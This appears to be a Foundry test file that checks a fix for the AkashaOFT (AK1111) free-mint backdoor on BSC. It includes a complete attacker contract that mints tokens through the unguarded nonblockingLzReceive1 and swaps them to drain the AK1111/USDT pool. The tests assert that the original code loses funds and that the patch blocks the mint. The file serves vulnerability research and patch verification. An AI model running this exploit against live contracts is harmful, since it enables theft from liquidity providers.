// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";

// Patch verification for the AkashaOFT (AK1111, Nov 2024) free-mint backdoor.
//
// The fix (patch/fix.diff): OFT.nonblockingLzReceive1() starts with
// require(_msgSender() == address(this)), the guard of the real nonblockingLzReceive().
// The patched runtime in patch/runtime/<address>.hex is the patched source (patch/src/...)
// compiled with the on-chain contract's exact compiler settings, immutables carried over; it
// is built by crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM
// Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2024-11-Ak1111_exp --match-path test/Ak1111_patch.sol -vv

address constant P_BSC_USD = 0x55d398326f99059fF775485246999027B3197955;
address constant P_AK1111 = 0xc3B1b45e5784A8efececfC0BE2E28247d3f49963;
address constant P_CAKE_LP = 0x794ed5E8251C4A8D321CA263D9c0bC8Ecf5fA1FF;
address constant P_PANCAKE_ROUTER = 0x10ED43C718714eb63d5aA57B78B54704E256024E;

interface IERC20P {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IAkashaOFT is IERC20P {
    function nonblockingLzReceive1(uint16 _srcChainId, address _srcAddress, uint256 _nonce, bytes memory _payload)
        external;
    function owner() external view returns (address);
    function lzEndpoint() external view returns (address);
    function setTrustedRemote(uint16 _remoteChainId, bytes calldata _path) external;
    function lzReceive(uint16 _srcChainId, bytes calldata _srcAddress, uint64 _nonce, bytes calldata _payload)
        external;
}

interface IPancakeRouterP {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

/// The DeFiHackLabs attack from test/Ak1111_exp.sol (testExploit), moved into its own
/// contract so it can run against both versions.
contract Ak1111Attacker {
    function run() external {
        IAkashaOFT ak1111 = IAkashaOFT(P_AK1111);
        uint256 ak1111Balance = ak1111.balanceOf(P_CAKE_LP);

        ak1111.nonblockingLzReceive1(0, address(this), ak1111Balance, "");

        ak1111.approve(P_PANCAKE_ROUTER, type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = P_AK1111;
        path[1] = P_BSC_USD;
        IPancakeRouterP(P_PANCAKE_ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(
            ak1111Balance, 0, path, address(this), block.timestamp
        );
    }
}

contract Ak1111PatchTest is Test {
    IAkashaOFT constant AK = IAkashaOFT(P_AK1111);
    IERC20P constant USDT = IERC20P(P_BSC_USD);
    string constant PATCHED_RUNTIME = "patch/runtime/0xc3b1b45e5784a8efececfc0be2e28247d3f49963.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 44_280_829 - 1);
        vm.label(P_AK1111, "AkashaOFT");
        vm.label(P_CAKE_LP, "AK1111/USDT pair");
    }

    function _applyPatch() internal {
        vm.etch(P_AK1111, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: on the original code the free mint drains about half of the pair's USDT.
    function test_vulnerable_freeMintDrainsPool() public {
        uint256 pairUsdtBefore = USDT.balanceOf(P_CAKE_LP);
        uint256 supplyBefore = AK.totalSupply();
        Ak1111Attacker attacker = new Ak1111Attacker();
        attacker.run();
        uint256 profit = USDT.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: AK1111 minted for free", AK.totalSupply() - supplyBefore, 18);
        emit log_named_decimal_uint("vulnerable: attacker USDT", profit, 18);
        emit log_named_decimal_uint("vulnerable: pair USDT before", pairUsdtBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair USDT after", USDT.balanceOf(P_CAKE_LP), 18);
        assertGt(profit, 15_000 ether, "vulnerable token should let the pool be drained");
    }

    /// The patched contract: the same attack reverts at the backdoor, nothing is minted and
    /// the pair keeps its USDT.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 pairUsdtBefore = USDT.balanceOf(P_CAKE_LP);
        uint256 pairAkBefore = AK.balanceOf(P_CAKE_LP);
        uint256 supplyBefore = AK.totalSupply();
        Ak1111Attacker attacker = new Ak1111Attacker();

        vm.expectRevert(bytes("NonblockingLzApp: caller must be LzApp"));
        attacker.run();

        emit log_named_decimal_uint("patched: pair USDT", USDT.balanceOf(P_CAKE_LP), 18);
        emit log_named_decimal_uint("patched: AK1111 totalSupply", AK.totalSupply(), 18);
        assertEq(USDT.balanceOf(P_CAKE_LP), pairUsdtBefore, "pair keeps its USDT");
        assertEq(AK.balanceOf(P_CAKE_LP), pairAkBefore, "pair AK1111 unchanged");
        assertEq(AK.totalSupply(), supplyBefore, "no AK1111 minted");
        assertEq(USDT.balanceOf(address(attacker)), 0, "attacker gets no USDT");
        assertEq(AK.balanceOf(address(attacker)), 0, "attacker gets no AK1111");

        // Direct call from an EOA is rejected too.
        vm.prank(makeAddr("anyone"));
        vm.expectRevert(bytes("NonblockingLzApp: caller must be LzApp"));
        AK.nonblockingLzReceive1(0, makeAddr("anyone"), 1 ether, "");
    }

    /// The patch keeps the token working: an authenticated LayerZero message from a trusted
    /// remote still mints, and the minted tokens transfer normally.
    function test_patched_lzReceiveStillMintsAndTransfers() public {
        _applyPatch();
        uint16 srcChainId = 102;
        address remoteOft = makeAddr("remoteOft");
        bytes memory path = abi.encodePacked(remoteOft, P_AK1111);

        vm.prank(AK.owner());
        AK.setTrustedRemote(srcChainId, path);

        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        uint256 supplyBefore = AK.totalSupply();
        bytes memory payload = abi.encode(uint16(0), abi.encodePacked(alice), uint256(100 ether));

        vm.prank(AK.lzEndpoint());
        AK.lzReceive(srcChainId, path, 1, payload);
        assertEq(AK.balanceOf(alice), 100 ether, "bridged amount credited");
        assertEq(AK.totalSupply(), supplyBefore + 100 ether, "supply grows by the bridged amount");

        vm.prank(alice);
        AK.transfer(bob, 40 ether);
        assertEq(AK.balanceOf(alice), 60 ether);
        assertEq(AK.balanceOf(bob), 40 ether);

        // A message from an untrusted remote is still rejected by the endpoint path.
        vm.prank(AK.lzEndpoint());
        vm.expectRevert(bytes("LzApp: invalid source sending contract"));
        AK.lzReceive(srcChainId, abi.encodePacked(makeAddr("evil"), P_AK1111), 2, payload);
    }
}
